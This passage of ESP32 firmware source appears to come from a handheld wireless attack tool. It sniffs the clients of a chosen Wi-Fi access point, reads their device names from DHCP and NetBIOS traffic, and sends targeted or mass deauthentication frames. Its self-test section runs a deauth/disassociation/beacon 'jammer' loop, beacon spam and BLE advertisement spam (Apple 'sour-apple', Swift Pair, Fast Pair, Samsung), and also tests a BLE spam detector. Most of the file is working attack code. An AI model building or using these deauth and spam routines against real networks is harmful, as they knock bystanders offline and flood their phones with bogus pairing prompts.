        String shown = translitUtf8ToAscii(String(name));
        copyText(name, sizeof(name), shown.c_str());
        sanitizeText(name);
        clientTouch(p + 10, clientsRssiNow, name);
        return;
      }
      o += 2 + olen;
    }
  }

  if (sport == 137 || dport == 137) {                 // NetBIOS name service
    if (len < pay + 15) return;
    char name[20];
    memcpy(name, p + pay + 13, 15);
    name[15] = '\0';
    for (uint8_t i = 0; i < 15; i++) {
      if (name[i] == ' ' || name[i] == 0) { name[i] = '\0'; break; }
    }
    String shown = translitUtf8ToAscii(String(name));
    copyText(name, sizeof(name), shown.c_str());
    sanitizeText(name);
    if (name[0] != '\0') clientTouch(p + 10, clientsRssiNow, name);
  }
}

// Called from wifiSnifferCb() for every frame while SNIFF_CLIENTS is active.
void clientsSniffFrame(const uint8_t* p, int len, uint8_t ftype,
                       uint8_t subtype) {
  if (len < 24) return;
  const uint8_t* a1 = p + 4;
  const uint8_t* a2 = p + 10;
  const uint8_t* a3 = p + 16;

  bool fromBssid = (memcmp(a2, clientsBssid, 6) == 0);
  bool toBssid = (memcmp(a1, clientsBssid, 6) == 0) ||
                 (memcmp(a3, clientsBssid, 6) == 0);

  if (ftype == 2 && (fromBssid || toBssid)) {
    const uint8_t* client = fromBssid ? a1 : a2;
    clientTouch(client, clientsRssiNow, nullptr);
    clientParseNames(p, len, subtype);
  }
}

// Unicast deauth to one client (addr1 = client, addr2/3 = AP).
int buildDeauthTarget(uint8_t* f, const uint8_t* dst, const uint8_t* bssid) {
  memset(f, 0, 26);
  f[0] = 0xC0; f[1] = 0x00;
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  f[24] = 0x07; f[25] = 0x00;
  return 26;
}

void clientsStart(uint8_t apIndex) {
  if (apIndex >= apCount) return;
  clientsReset();
  memcpy(clientsBssid, apList[apIndex].bssid, 6);
  clientsChannel = apList[apIndex].channel;
  copyText(clientsSsid, sizeof(clientsSsid), apList[apIndex].ssid);

  if (!wifiStartSniff(SNIFF_CLIENTS, PROMIS_TRAFFIC)) return;
  wifiSetChannel(clientsChannel);
  wtPhase = 1;
  uiDirty = true;
  Serial.printf("Clients: AP %02X:%02X:%02X ch=%u\n",
                clientsBssid[0], clientsBssid[1], clientsBssid[2],
                (unsigned)clientsChannel);
}

void deauthClientsStart() {
  if (!wifiStart()) return;
  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;
  wifiSetChannel(clientsChannel);
  clientsSent = 0;
  clientsErrors = 0;
  clientsLastTx = 0;
  wtPhase = 2;
  uiDirty = true;
  Serial.println("Clients: deauth started");
}

void serviceClients() {
  if (wtPhase != 1) return;
  if ((uint32_t)(millis() - wtUiTick) >= 300) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void serviceClientsTx() {
  if (wtPhase != 2) return;
  uint32_t now = millis();
  if ((uint32_t)(now - clientsLastTx) < 40) return;
  clientsLastTx = now;

  uint8_t n;
  uint8_t macs[CLIENT_MAX][6];
  uint16_t mask;
  bool all;
  portENTER_CRITICAL(&clientMux);
  n = clientCount;
  if (n > CLIENT_MAX) n = CLIENT_MAX;
  for (uint8_t i = 0; i < n; i++) memcpy(macs[i], clientList[i].mac, 6);
  mask = clientSelMask;
  all = clientAll;
  portEXIT_CRITICAL(&clientMux);

  if (!all && mask == 0) { wtPhase = 1; uiDirty = true; return; }

  for (uint8_t i = 0; i < n; i++) {
    if (!all && !(mask & (uint16_t)(1u << i))) continue;
    int len = buildDeauthTarget(wtFrame, macs[i], clientsBssid);
    if (sendRawFrame(wtFrame, len) == ESP_OK) clientsSent++;
    else { clientsErrors++; break; }
  }

  if ((uint32_t)(now - wtUiTick) >= 250) {
    wtUiTick = now;
    uiDirty = true;
  }
}

void drawClientsScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("CLIENTS: pick AP");
    if (apCount == 0) {
      display.setCursor(0, 20);
      display.print(scanRunning ? "Scanning..."
                                : "No networks");
      printFooter("# rescan  *exit");
      return;
    }
    listWindow(apCount, wtSel, 5, &wtTop);
    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= apCount) break;
      drawApLine(11 + (int16_t)r * 9, index, index == wtSel);
    }
    printFooter("A/B #start *exit");
    return;
  }

  char title[24];
  if (wtPhase == 2) snprintf(title, sizeof(title), "DEAUTH %lu",
                             (unsigned long)clientsSent);
  else snprintf(title, sizeof(title), "CLIENTS %u",
                (unsigned)clientCount);
  drawHeader(title);

  if (wtPhase == 2) {
    char line[28];
    snprintf(line, sizeof(line), "Sent %lu  Err %lu",
             (unsigned long)clientsSent, (unsigned long)clientsErrors);
    display.setCursor(0, 18); display.print(line);
    snprintf(line, sizeof(line), "%.26s", clientsSsid[0] ? clientsSsid : "AP");
    display.setCursor(0, 34); display.print(line);
    printFooter("# stop  *exit");
    return;
  }

  if (clientCount == 0) {
    display.setCursor(0, 20);
    display.print("Listening data...");
    display.setCursor(0, 34);
    display.print("C tick 1=ALL");
    printFooter("#run 1=ALL *exit");
    return;
  }

  uint8_t total = (uint8_t)(clientCount + 1);   // row 0 = ALL CLIENTS
  if (wtSel >= total) wtSel = (uint8_t)(total - 1);
  listWindow(total, wtSel, 5, &wtTop);
  for (uint8_t r = 0; r < 5; r++) {
    uint8_t index = (uint8_t)(wtTop + r);
    if (index >= total) break;

    char line[30];
    if (index == 0) {
      snprintf(line, sizeof(line), "[%c] %s", clientAll ? 'x' : ' ',
               "ALL CLIENTS");
      drawRow(11 + (int16_t)r * 9, line, index == wtSel);
      continue;
    }

    uint8_t ci = (uint8_t)(index - 1);
    bool ticked = clientAll || (clientSelMask & (uint16_t)(1u << ci));
    char tail[22];
    if (clientList[ci].name[0] != '\0') {
      strncpy(tail, clientList[ci].name, sizeof(tail) - 1);
      tail[sizeof(tail) - 1] = '\0';
    } else if (clientList[ci].vendor[0] != '\0') {
      char mac[16];
      macToText(clientList[ci].mac, mac, sizeof(mac), true);
      snprintf(tail, sizeof(tail), "%s %.6s", clientList[ci].vendor,
               mac + 6);
    } else {
      macToText(clientList[ci].mac, tail, sizeof(tail), true);
    }

    snprintf(line, sizeof(line), "[%c] %.14s", ticked ? 'x' : ' ', tail);
    drawRow(11 + (int16_t)r * 9, line, index == wtSel);
  }
  printFooter("C tick #run 1=ALL");
}

void handleClientsKey(char key) {
  static DigitNavState cliNav = {0, 0};

  if (wtPhase == 0) {
    if (key == 'A') { if (wtSel > 0) wtSel--; uiDirty = true; }
    else if (key == 'B') { if (apCount > 0 && wtSel + 1 < apCount) wtSel++; uiDirty = true; }
    else if (key == '#') {
      if (apCount == 0) wifiStartScan();
      else clientsStart(wtSel);
    }
    return;
  }

  if (wtPhase == 2) {
    if (key == '#' || key == '*') {
      wtPhase = 1;
      uiDirty = true;
    }
    return;
  }

  uint8_t total = (uint8_t)(clientCount + 1);
  if (wtSel >= total) wtSel = 0;

  if (key == '1') {
    clientAll = !clientAll;
    uiDirty = true;
    return;
  }
  if (key == 'C') {
    if (wtSel == 0) {
      clientAll = !clientAll;
    } else if (!clientAll) {
      clientSelMask ^= (uint16_t)(1u << (wtSel - 1));
    }
    uiDirty = true;
    return;
  }
  if (key == '#') {
    if (!clientAll && clientSelMask == 0) return;
    deauthClientsStart();
    return;
  }
  if (key == 'A') {
    if (wtSel > 0) wtSel--;
    uiDirty = true;
  } else if (key == 'B') {
    if (wtSel + 1 < total) wtSel++;
    uiDirty = true;
  } else if (digitNavEvent(key, total, &wtSel, &cliNav, millis())) {
    if (wtSel == 0) clientAll = !clientAll;
    else clientSelMask ^= (uint16_t)(1u << (wtSel - 1));
    uiDirty = true;
  }
}

// ===========================================================================
// Self-test (only with -DWT_RAW_SELFTEST)
// ===========================================================================
#ifdef WT_RAW_SELFTEST

void stPollSerialKeys() {
  // Test build only: keep USB-Serial/JTAG OUT RX armed. The USB modem
  // PHY-route helpers mask all controller interrupts, so re-arm the CDC
  // receive path on every poll before reading host keys.
  usb_serial_jtag_ll_ena_intr_mask(USB_SERIAL_JTAG_INTR_SERIAL_IN_EMPTY |
                                   USB_SERIAL_JTAG_INTR_SERIAL_OUT_RECV_PKT |
                                   USB_SERIAL_JTAG_INTR_BUS_RESET);
  while (Serial.available() > 0) {
    char c = (char)Serial.read();
    if (c == '\r' || c == '\n' || c == ' ') continue;
    Serial.printf("[KEY '%c'] mode=%u tool=%u phase=%u\n",
                  c, (unsigned)mode, (unsigned)wtTool, (unsigned)wtPhase);
    handleKey(c);
    Serial.printf("[KEY '%c'] -> mode=%u tool=%u phase=%u ble=%d adv=%d scan=%d\n",
                  c, (unsigned)mode, (unsigned)wtTool, (unsigned)wtPhase,
                  (int)bleReady, (int)bleAdvActive, (int)bleScanActive);
  }
}

void stTxFrame(const char* name, uint8_t fc0) {
  uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
  int len = 0;
  const uint8_t* buf = wtFrame;

  if (fc0 == 0x80) {
    len = buildBeaconFrame("SELFTEST", bssid, 1);
  } else {
    uint8_t tmp[26];
    len = buildMgmtBroadcast(tmp, bssid, fc0, 7);
    memcpy(wtFrame, tmp, (size_t)len);
  }

  esp_err_t e = sendRawFrame(buf, len);
  Serial.printf("TX %-9s len=%3d err=%d\n", name, len, (int)e);
}

void stWifiTest() {
  Serial.println("--- WIFI RAW TX ---");
  if (!wifiStart()) {
    Serial.println("WIFI: start FAILED");
    return;
  }
  wifiSetChannel(1);
  delay(150);

  stTxFrame("deauth", 0xC0);
  delay(30);
  stTxFrame("disassoc", 0xA0);
  delay(30);
  stTxFrame("beacon", 0x80);
  delay(30);

  uint32_t ok = 0, err = 0;
  uint32_t t0 = millis();
  for (int pass = 0; pass < 50; pass++) {
    uint8_t burst = 0;
    while (burst < 8) {
      uint8_t mac[6];
      randomMac(mac);

      int len = 0;
      uint8_t kind = (uint8_t)(wtRandom() % 10);
      if (kind < 2) {
        len = buildMgmtBroadcast(wtFrame, mac, 0xC0, 7);
      } else if (kind < 4) {
        len = buildMgmtBroadcast(wtFrame, mac, 0xA0, 7);
      } else {
        char ssid[17];
        snprintf(ssid, sizeof(ssid), "J%08lX", (unsigned long)wtRandom());
        len = buildBeaconFrame(ssid, mac, 1);
      }
      if (sendRawFrame(wtFrame, len) != ESP_OK) {
        if (burst == 0) err++;
        break;
      }
      ok++;
      burst++;
    }
    delay(2);
  }
  uint32_t dt = millis() - t0;
  Serial.printf("JAMMER loop: ok=%lu err=%lu  ~%lu fps (%lu ms)\n",
                (unsigned long)ok, (unsigned long)err,
                (unsigned long)(ok * 1000 / (dt ? dt : 1)), (unsigned long)dt);

  wirelessRadioOff();
  delay(100);
}

void stBleAdvTest() {
  Serial.println("--- BLE ADVERTISING ---");
  if (!bleStart()) {
    Serial.println("BLE: init FAILED");
    return;
  }

  bleSent = 0; bleErrors = 0;
  uint32_t t0 = millis();
  for (int i = 0; i < 60; i++) {
    bleBuildSourApple((uint8_t)i);
    bleAdvertiseOnce();
    delay(10);
  }
  Serial.printf("BLE sour-apple: sent=%lu err=%lu %lu ms\n",
                (unsigned long)bleSent, (unsigned long)bleErrors,
                (unsigned long)(millis() - t0));

  bleStopAdvertising();

  bleSent = 0; bleErrors = 0;
  for (int i = 0; i < 20; i++) {
    bleBuildSwiftPair((uint8_t)i);
    bleAdvertiseOnce();
    delay(10);
  }
  Serial.printf("BLE swift-pair: sent=%lu err=%lu\n",
                (unsigned long)bleSent, (unsigned long)bleErrors);

  bleSent = 0; bleErrors = 0;
  for (int i = 0; i < 20; i++) {
    bleBuildFastPair((uint8_t)i);
    bleAdvertiseOnce();
    delay(10);
  }
  Serial.printf("BLE fast-pair: sent=%lu err=%lu\n",
                (unsigned long)bleSent, (unsigned long)bleErrors);

  bleSent = 0; bleErrors = 0; bleVariant = 0;
  for (int i = 0; i < 10; i++) {
    bleBuildSamsung((uint8_t)i);
    bleAdvertiseOnce();
    delay(10);
  }
  bleBuildSamsung(0);
  Serial.printf("BLE samsung: sent=%lu err=%lu cid=%02X%02X len=%u\n",
                (unsigned long)bleSent, (unsigned long)bleErrors,
                blePayload[2], blePayload[3], (unsigned)blePayloadLen);

  bleSent = 0; bleErrors = 0;
  for (uint8_t p = 0; p < BLE_OTHER_COUNT; p++) {
    for (uint8_t i = 0; i < 3; i++) {
      bleBuildOther(p, (uint8_t)(p * 3 + i));
      bleAdvertiseOnce();
      delay(10);
    }
  }
  bleBuildOther(BLE_OTHER_VIVO, 0);
  Serial.printf("BLE other: sent=%lu err=%lu vivo=%02X%02X len=%u\n",
                (unsigned long)bleSent, (unsigned long)bleErrors,
                blePayload[2], blePayload[3], (unsigned)blePayloadLen);
  bleBuildOther(BLE_OTHER_MIX, 0);
  Serial.printf("BLE other mix: cid=%02X%02X\n",
                blePayload[2], blePayload[3]);

  bleBuildSourApple(0);
  uint8_t kA = bleClassifyPayload(blePayload, blePayloadLen);
  bleBuildSwiftPair(0);
  uint8_t kS = bleClassifyPayload(blePayload, blePayloadLen);
  bleBuildFastPair(0);
  uint8_t kF = bleClassifyPayload(blePayload, blePayloadLen);
  Serial.printf("PARSER apple=%u swift=%u fast=%u (want 1/2/3)\n", kA, kS, kF);
  Serial.printf("BLE adv start status=%d errors=%lu\n",
                (int)bleAdvStartStatus, (unsigned long)bleErrors);

  bleStopAdvertising();
}

void stBleDetectorTest() {
  Serial.println("--- BLE DETECTOR E2E ---");
  bleDetectorStart();
  if (!bleScanActive) {
    Serial.println("BLE detector: scan NOT started");
    return;
  }
  delay(400);

  for (int i = 0; i < 40; i++) {
    bleBuildSourApple((uint8_t)i);
    bleAdvertiseOnce();
    delay(40);
  }
  delay(300);
  Serial.printf("DETECT apple: total=%lu A=%lu S=%lu F=%lu other=%lu hits=%u\n",
                (unsigned long)bleScanTotal,
                (unsigned long)bleCntApple, (unsigned long)bleCntSwift,
                (unsigned long)bleCntFast, (unsigned long)bleCntOther,
                (unsigned)bleHitCount);

  bleDetectorReset();
  for (int i = 0; i < 20; i++) {
    bleBuildSwiftPair((uint8_t)i);
    bleAdvertiseOnce();
    delay(40);
  }
  delay(300);
  Serial.printf("DETECT swift: total=%lu A=%lu S=%lu F=%lu other=%lu\n",
                (unsigned long)bleScanTotal,
                (unsigned long)bleCntApple, (unsigned long)bleCntSwift,
                (unsigned long)bleCntFast, (unsigned long)bleCntOther);

  bleDetectorReset();
  for (int i = 0; i < 20; i++) {
    bleBuildFastPair((uint8_t)i);
    bleAdvertiseOnce();
    delay(40);
  }
  delay(300);
  Serial.printf("DETECT fast: total=%lu A=%lu S=%lu F=%lu other=%lu\n",
                (unsigned long)bleScanTotal,
                (unsigned long)bleCntApple, (unsigned long)bleCntSwift,
                (unsigned long)bleCntFast, (unsigned long)bleCntOther);

  bleStopAdvertising();
  BLEScan* scan = BLEDevice::getScan();
  if (scan != nullptr) scan->stop();
  bleScanActive = false;
  bleDetectorReset();
}

void stSettingsTest() {
  Serial.println("--- SETTINGS / NVS ---");
  bool before = pbKeepAliveEnabled;
  toggleKeepAliveSetting();
  bool toggled = pbKeepAliveEnabled;
  toggleKeepAliveSetting();
  bool restored = pbKeepAliveEnabled;

  Preferences p;
  bool ok = p.begin(CFG_NAMESPACE, true);
  bool stored = ok ? p.getBool("pb_keep", true) : false;
  if (ok) p.end();

  Serial.printf("PB keep-alive: %d -> %d -> %d nvs=%d\n",
                before, toggled, restored, stored);

  UiMode beforeMode = mode;
  handleGlobalSettingsKey();
  bool opened = (mode == MODE_SETTINGS);
  handleGlobalSettingsKey();
  bool closed = (mode == beforeMode);
  Serial.printf("settings D: mode=%u open=%d back=%d\n",
                (unsigned)beforeMode, (int)opened, (int)closed);
}

void stDigitNavTest() {
  Serial.println("--- DIGIT NAV ---");
  uint8_t idx = 0;
  DigitNavState nav = {0, 0};
  bool t1 = digitNavEvent('3', 10, &idx, &nav, millis());
  bool t2 = digitNavEvent('3', 10, &idx, &nav, millis());
  bool z1 = digitNavEvent('0', 10, &idx, &nav, millis());
  bool z2 = digitNavEvent('0', 10, &idx, &nav, millis());
  Serial.printf("digit3: idx=%u t1=%d t2=%d | digit0: idx=%u t1=%d t2=%d\n",
                (unsigned)idx, t1, t2, (unsigned)idx, z1, z2);
}

void stInfiniteSsidTest() {
  Serial.println("--- RANDOM SSID ---");
  for (int i = 0; i < 5; i++) {
    char s[17];
    makeRandomSsid(s, sizeof(s));
    Serial.printf("ssid[%d]=%s\n", i, s);
  }
}

void stBleVendorTest() {
  Serial.println("--- BLE VENDOR PARSER ---");
  bleBuildSourApple(0);
  uint8_t a = bleClassifyVendor(blePayload, blePayloadLen);
  bleBuildSwiftPair(0);
  uint8_t m = bleClassifyVendor(blePayload, blePayloadLen);
  bleBuildFastPair(0);
  uint8_t g = bleClassifyVendor(blePayload, blePayloadLen);
  Serial.printf("VENDOR apple=%u ms=%u google=%u (want 1/2/3)\n", a, m, g);
}

static void stServiceFor(uint32_t ms) {
  uint32_t t0 = millis();
  while ((uint32_t)(millis() - t0) < ms) {
    serviceWireless();
    delay(5);
  }
}

static bool stWaitAps(uint32_t maxMs) {
  uint32_t t0 = millis();
  while (apCount == 0 && (uint32_t)(millis() - t0) < maxMs) stServiceFor(250);
  return apCount > 0;
}

static void stWifiToolTest() {
  Serial.println("--- WIFI TOOLS E2E ---");

  // Scan-mode chooser: verify Auto Fast starts async scans at 5 Hz.
  runWirelessTool(WT_AP_SCAN);
  Serial.printf("scan chooser active=%d\n", (int)wtScanSetup);
  handleWirelessToolKey('2');
  stServiceFor(8000);
  Serial.printf("SCAN auto-fast ticks=%lu starts=%lu ap=%u\n",
                (unsigned long)wtAutoPollTicks,
                (unsigned long)wtAutoScanStarts, (unsigned)apCount);
  wirelessExitToolToMenu();
  stServiceFor(200);

  for (uint8_t t = 0; t <= WT_BEACON_SPAM; t++) {
    runWirelessTool(t);

    if (wtScanSetup) {
      Serial.printf("  scan chooser tool=%u -> Classic\n", (unsigned)t);
      handleWirelessToolKey('1');
      if (t == WT_CHANNEL_ANALYZER) handleWirelessToolKey('#');
    }

    bool needsAps = (t == WT_AP_SCAN || t == WT_CHANNEL_ANALYZER ||
                     t == WT_RSSI_RADAR || t == WT_DEAUTH_ATTACK);
    if (needsAps) stWaitAps(8000);
    else stServiceFor(1500);

    if (t == WT_RSSI_RADAR && apCount > 0) {
      handleWirelessToolKey('#');
      stServiceFor(2000);
    }
    if (t == WT_DEAUTH_ATTACK && apCount > 0) {
      wtSel = 1;
      handleWirelessToolKey('C');
      if (apCount > 1) {
        wtSel = 2;
        handleWirelessToolKey('C');
      }
      Serial.printf("  deauth checkboxes mask=0x%06lX all=%d\n",
                    (unsigned long)deauthSelMask, (int)deauthAll);
      handleWirelessToolKey('#');
      Serial.printf("  deauth start all=%d mask=0x%06lX phase=%u\n",
                    (int)atkAll, (unsigned long)atkMask, (unsigned)wtPhase);
      stServiceFor(2000);
      handleWirelessToolKey('#');
    }
    if (t == WT_JAMMER || t == WT_BEACON_SPAM) {
      handleWirelessToolKey('#');
      stServiceFor(2000);
    }

    Serial.printf("wifi %2u %-18s ph=%u ap=%u sn=%u pps=%u de=%lu dis=%lu "
                  "atk=%lu/%lu jam=%lu/%lu bs=%lu radar=%d\n",
                  (unsigned)t, WT_NAMES[t], (unsigned)wtPhase,
                  (unsigned)apCount, (unsigned)sniffCount, (unsigned)pktPps,
                  (unsigned long)cntDeauth, (unsigned long)cntDisassoc,
                  (unsigned long)atkSent, (unsigned long)atkErrors,
                  (unsigned long)jamSent, (unsigned long)jamErrors,
                  (unsigned long)bsSent, (int)radarRssi);

    if (t == WT_BEACON_SPAM) {
      handleWirelessToolKey('1');
      stServiceFor(1500);
      Serial.printf("  infinite=%d nets=%lu ssid=%s\n",
                    (int)bsInfinite, (unsigned long)bsInfiniteNets,
                    bsCurSsid);
    }

    wirelessExitToolToMenu();
    stServiceFor(200);
  }
}

static void stDetectorPlumbingTest() {
  bleDetectorReset();
  uint8_t mac[6] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66};
  bleDetectorAccount(1, mac, -40);
  bleDetectorAccount(2, mac, -50);
  bleDetectorAccount(3, mac, -60);
  bleDetectorAccount(0, mac, -70);
  Serial.printf("DETECT plumbing: total=%lu A=%lu S=%lu F=%lu o=%lu "
                "hits=%u alarm=%d\n",
                (unsigned long)bleScanTotal, (unsigned long)bleCntApple,
                (unsigned long)bleCntSwift, (unsigned long)bleCntFast,
                (unsigned long)bleCntOther, (unsigned)bleHitCount,
                (int)(bleAlarmUntil > millis()));
  bleDetectorReset();
}

static void stBleToolTest() {
  Serial.println("--- BLE TOOLS E2E ---");
  stDetectorPlumbingTest();

  for (uint8_t i = 0; i < WT_BLE_COUNT; i++) {
    uint8_t t = (uint8_t)(WT_WIFI_COUNT + i);
    runWirelessTool(t);

    if (t == WT_BLE_JAMMER || t == WT_BLE_SPAM) {
      stServiceFor(500);
      handleWirelessToolKey('#');
      stServiceFor(2500);
      if (t == WT_BLE_SPAM) {
        uint32_t elapsed = millis() - bleStartMs;
        uint32_t avgGap = bleRotGaps ? (bleRotSumMs / bleRotGaps) : 0;
        uint32_t minGap = bleRotGaps ? bleRotMinMs : 0;
        uint32_t maxGap = bleRotGaps ? bleRotMaxMs : 0;
        Serial.printf("BLE spam rotation: mode=%s cycles=%lu elapsed=%lu ms "
                      "gaps=%lu avg=%lu min=%lu max=%lu ms "
                      "order=%s,%s,%s,%s,%s,%s\n",
                      BLE_SPAM_NAMES[bleSpamMode], (unsigned long)bleCycles,
                      (unsigned long)elapsed, (unsigned long)bleRotGaps,
                      (unsigned long)avgGap, (unsigned long)minGap,
                      (unsigned long)maxGap,
                      BLE_SPAM_NAMES[0], BLE_SPAM_NAMES[1], BLE_SPAM_NAMES[2],
                      BLE_SPAM_NAMES[3], BLE_SPAM_NAMES[4],
                      BLE_SPAM_NAMES[5]);
      }
    } else {
      stServiceFor(6000);
      if (t == WT_BLE_TRACKER && bleDevCount > 0) {
        handleWirelessToolKey('#');
        stServiceFor(2500);
      }
    }

    Serial.printf("ble %2u %-20s ph=%u sent=%lu err=%lu dev=%u "
                  "det=%lu vend=%lu rssi=%d\n",
                  (unsigned)t, WT_NAMES[t], (unsigned)wtPhase,
                  (unsigned long)bleSent, (unsigned long)bleErrors,
                  (unsigned)bleDevCount, (unsigned long)bleScanTotal,
                  (unsigned long)bleVendTotal, (int)trackerRssi);

    wirelessExitToolToMenu();
    stServiceFor(200);
  }
}

static void stNewFeatureTest() {
  Serial.println("--- TRANSLIT / LED / CHECKBOX / GATT / BEACON ---");

  String t1 = translitUtf8ToAscii("Дом");
  String t2 = translitUtf8ToAscii("Роутер");
  String t3 = translitUtf8ToAscii("Теле2");
  String t4 = translitUtf8ToAscii("Ёж");
  Serial.printf("translit: %s %s %s %s\n", t1.c_str(), t2.c_str(),
                t3.c_str(), t4.c_str());

  uint8_t ledModeBefore = ledModeIdx;
  uint8_t ledBrightBefore = ledBrightPct;
  for (uint8_t i = 0; i < LED_MODE_COUNT; i++) {
    ledCycleMode();
    ledService();
    delay(30);
  }
  Serial.printf("LED modes cycled -> %s, bright=%u\n",
                ledModeName(ledModeIdx), (unsigned)ledBrightPct);
  ledModeIdx = ledModeBefore;
  ledBrightPct = ledBrightBefore;
  ledSave();
  Preferences ldp;
  bool ldo = ldp.begin(CFG_NAMESPACE, true);
  uint8_t nvsMode = ldo ? ldp.getUChar("led_mode", 99) : 99;
  uint8_t nvsBright = ldo ? ldp.getUChar("led_bright", 0) : 0;
  if (ldo) ldp.end();
  Serial.printf("LED nvs mode=%u bright=%u (want %u/%u)\n",
                (unsigned)nvsMode, (unsigned)nvsBright,
                (unsigned)ledModeBefore, (unsigned)ledBrightBefore);
  ledModeIdx = LED_OFF;
  ledService();

  uint16_t maskBefore = wtChanMask;
  wtChanMask = 0x0005;                    // channels 1 + 3
  uint8_t next = chanMaskNext(1);
  bool has1 = chanMaskHas(1), has2 = chanMaskHas(2), has3 = chanMaskHas(3);
  Serial.printf("chan mask count=%u next(1)=%u has1=%d has2=%d has3=%d\n",
                (unsigned)chanMaskCount(), (unsigned)next,
                (int)has1, (int)has2, (int)has3);
  wtChanMask = maskBefore;

  char u16[24], u128[40];
  BLEUUID small((uint16_t)0x180F);
  BLEUUID longUuid("0000fee0-0000-1000-8000-00805f9b34fb");
  gattUuidText(small, u16, sizeof(u16));
  gattUuidText(longUuid, u128, sizeof(u128));
  Serial.printf("gatt %s %s svc=%s chr=%s\n", u16, u128,
                gattServiceName(0x180F), gattCharName(0x2A19));

  bleBeaconReset();
  uint8_t mac[6] = {0xAA, 0xBB, 0xCC, 0x11, 0x22, 0x33};

  uint8_t ib[27] = {26, 0xFF, 0x4C, 0x00, 0x02, 0x15,
                    0xE2, 0xC5, 0x6D, 0xB5, 0xDF, 0xFB, 0x48, 0xD2,
                    0xB0, 0x60, 0xD0, 0xF5, 0xA7, 0x10, 0x96, 0xE0,
                    0x12, 0x34, 0x00, 0x2A, 0xC5};
  beaconParsePayload(ib, sizeof(ib), mac, -55);

  uint8_t ed[] = {13, 0x16, 0xAA, 0xFE, 0x10, 0x00, 0x03,
                  'k', 'k', 'o', 's', '.', 'i', 'o'};
  beaconParsePayload(ed, sizeof(ed), mac, -61);

  uint8_t bh[] = {12, 0x16, 0xD2, 0xFC, 0x40,
                  0x02, 0x29, 0x09, 0x03, 0x2E, 0x16, 0x01, 0x57};
  beaconParsePayload(bh, sizeof(bh), mac, -67);

  uint8_t atc[] = {10, 0x16, 0x1A, 0x18,
                   0x56, 0x08, 0xD7, 0x11, 0xB8, 0x0B, 0x4E};
  beaconParsePayload(atc, sizeof(atc), mac, -72);

  Serial.printf("beacon count=%u total=%lu iB=%lu Ed=%lu S=%lu\n",
                (unsigned)beaconCount, (unsigned long)beaconTotal,
                (unsigned long)beaconIbeacon, (unsigned long)beaconEddy,
                (unsigned long)beaconSensor);
  for (uint8_t k = 0; k < beaconCount; k++) {
    Serial.printf("  beacon[%u] %s | %s\n", (unsigned)k,
                  beaconList[k].line1, beaconList[k].line2);
  }
  bleBeaconReset();
}

void rawTxSelfTest() {
  Serial.println("=== SELFTEST START ===");

  stWifiTest();
  stBleAdvTest();
  stBleDetectorTest();
  stSettingsTest();
  stDigitNavTest();
  stInfiniteSsidTest();
  stBleVendorTest();
  stNewFeatureTest();
  stWifiToolTest();
  stBleToolTest();
  stBrowserTest();
  stEggModelTest();
  um_SelfTest();

  wirelessRadioOff();
  goMain();

  // Test-build helper: if the board has saved browser Wi-Fi credentials,
  // reconnect so HTTP Loading cancellation can be checked over serial keys.
  {
    Preferences wp;
    if (wp.begin("kkos_cfg", true)) {
      String ssid = wp.getString("wifi_ssid", "");
      String pass = wp.getString("wifi_pass", "");
      wp.end();
      if (ssid.length() > 0) {
        Serial.printf("ST WIFI saved ssid=%s\n", ssid.c_str());
        if (wifiStart()) {
          WiFi.begin(ssid.c_str(), pass.c_str());
          uint32_t t0 = millis();
          while (WiFi.status() != WL_CONNECTED &&
                 (uint32_t)(millis() - t0) < 8000) delay(100);
          Serial.printf("ST WIFI connected=%d ip=%s\n",
                        WiFi.status() == WL_CONNECTED ? 1 : 0,
                        WiFi.localIP().toString().c_str());
        }
      } else {
        Serial.println("ST WIFI: no saved creds");
      }
    }
  }

  Serial.println("=== SELFTEST END (serial key mode) ===");
}
#endif




